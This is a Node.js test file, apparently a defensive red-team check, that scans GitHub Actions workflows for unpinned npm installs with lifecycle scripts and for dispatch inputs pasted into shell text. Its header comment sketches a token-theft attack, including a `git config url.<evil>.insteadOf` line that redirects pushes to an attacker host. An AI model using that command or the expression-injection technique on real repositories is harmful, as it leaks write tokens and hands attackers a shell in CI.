'use strict';
// Audit Bot red-team (WEB ATTACKER) test, A Few Pools commit 89c4f22.
// Attack 1 (dependency -> write token): bot-paper.yml runs `npm ci || npm install` in bot/ WITH lifecycle scripts,
// in a job that holds contents:write + actions:write. If `npm ci` fails (lockfile drift, a registry hiccup) it falls
// back to `npm install`, which resolves fresh versions outside the lockfile. Any install script (a compromised or
// typosquatted transitive dependency) runs in that job and can, e.g., `git config --global url.<evil>.insteadOf
// https://github.com/`, so the later "Save results" step pushes with x-access-token:$GH_TOKEN to the attacker, or
// leave a wrapper on PATH that reads the token from the env of later steps. persist-credentials:false does not help:
// the token is put into the push URL in a later step of the same job.
// Attack 2 (expression injection): bot-paper.yml puts ${{ github.event.inputs.minutes }} / runs straight into
// `run:` shell text (timeout "${{ ... }}m", $(( ${{ ... }} - 1 )), -f "inputs[minutes]=${{ ... }}"), and re-dispatches
// itself with the same value; anyone with write/dispatch access (or a stolen token with actions:write) gets shell
// in a job holding a contents:write token. Inputs should go through env: and be validated.
// Asserts the SAFE behaviour. Fails if the risky pattern is present.
const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const path = require('path');

const ROOT = path.join(__dirname, '..', '..');
const WF = path.join(ROOT, '.github', 'workflows');
const files = fs.existsSync(WF) ? fs.readdirSync(WF).filter(f => /\.ya?ml$/.test(f)) : []; // none kept now (no-host-ci.test.js)

test('attack: workflows holding a write token must not run unpinned installs or install scripts', () => {
  const bad = [];
  for (const f of files) {
    const y = fs.readFileSync(path.join(WF, f), 'utf8');
    if (!/(contents|actions|issues|pull-requests|packages|id-token)\s*:\s*write/.test(y)) continue;
    for (const line of y.split(/\r?\n/)) {
      if (!/\bnpm\s+(ci|install|i)\b/.test(line)) continue;
      if (/\|\|\s*npm\s+(install|i)\b/.test(line) || /\bnpm\s+(install|i)\b/.test(line)) bad.push(`${f}: unpinned install: ${line.trim()}`);
      else if (!/--ignore-scripts/.test(line)) bad.push(`${f}: install scripts allowed: ${line.trim()}`);
    }
  }
  assert.deepStrictEqual(bad, [], 'ATTACK SURFACE (dependency code with a write token):\n' + bad.join('\n'));
});

test('attack: workflow_dispatch inputs must not be pasted into shell text', () => {
  const bad = [];
  for (const f of files) {
    const lines = fs.readFileSync(path.join(WF, f), 'utf8').split(/\r?\n/);
    let inRun = false, runIndent = -1;
    for (const line of lines) {
      const ind = line.search(/\S/);
      if (/^\s*(-\s+)?run:\s*/.test(line)) { inRun = true; runIndent = ind; if (/run:\s*[^|>\s]/.test(line) && /\$\{\{\s*(github\.event\.inputs|inputs)\./.test(line)) bad.push(`${f}: ${line.trim()}`); continue; }
      if (inRun && ind >= 0 && ind <= runIndent) inRun = false;
      if (inRun && /\$\{\{\s*(github\.event\.inputs|inputs)\./.test(line)) bad.push(`${f}: ${line.trim()}`);
    }
  }
  assert.deepStrictEqual(bad, [], 'ATTACK SURFACE (expression injection into run:):\n' + bad.join('\n'));
});
